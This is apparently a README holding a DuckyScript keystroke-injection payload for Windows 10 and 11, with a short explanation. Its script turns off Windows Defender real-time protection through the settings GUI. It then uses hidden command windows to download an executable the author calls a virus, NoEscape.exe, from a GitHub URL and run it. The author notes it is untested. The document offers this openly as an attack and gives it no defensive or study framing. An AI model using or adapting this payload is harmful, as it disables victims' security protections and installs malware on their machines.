# Payload: Download and run NoEscape.exe

### Target : Windows 10 And Windows 11

**Note: This has _not_ been tested _yet_.**

Also, I'm just going off what I know and some other scripts.

```
REM Disable Windows Defender
DELAY 1000
GUI 
DELAY 500
STRING virus & threat protection
ENTER
DELAY 3000
TAB
REPEAT 3
DELAY 200
ENTER
DELAY 200
SPACE 
DELAY 3000
ALT y
REM Download NoEscape.exe
DELAY 1000
GUI r
DELAY 300
STRING cmd.exe -w hidden -c "start chrome -w hidden https://raw.githubusercontent.com/WinparWinpar/duckyscripts/main/NoEscape.exe"
REM Run NoEscape.exe
DELAY 1000
GUI r
DELAY 300
STRING cmd.exe -w hidden -c "cd %USERPROFILE%\Downloads && .\NoEscape.exe && exit"
```

### How it works

First, it disables Windows Defender Real Time Protection, allowing the download of viruses and malicious software, then it accually downloads a virus (NoEscape.exe) via this github page and chrome and finally it runs NoEscape.exe via command prompt.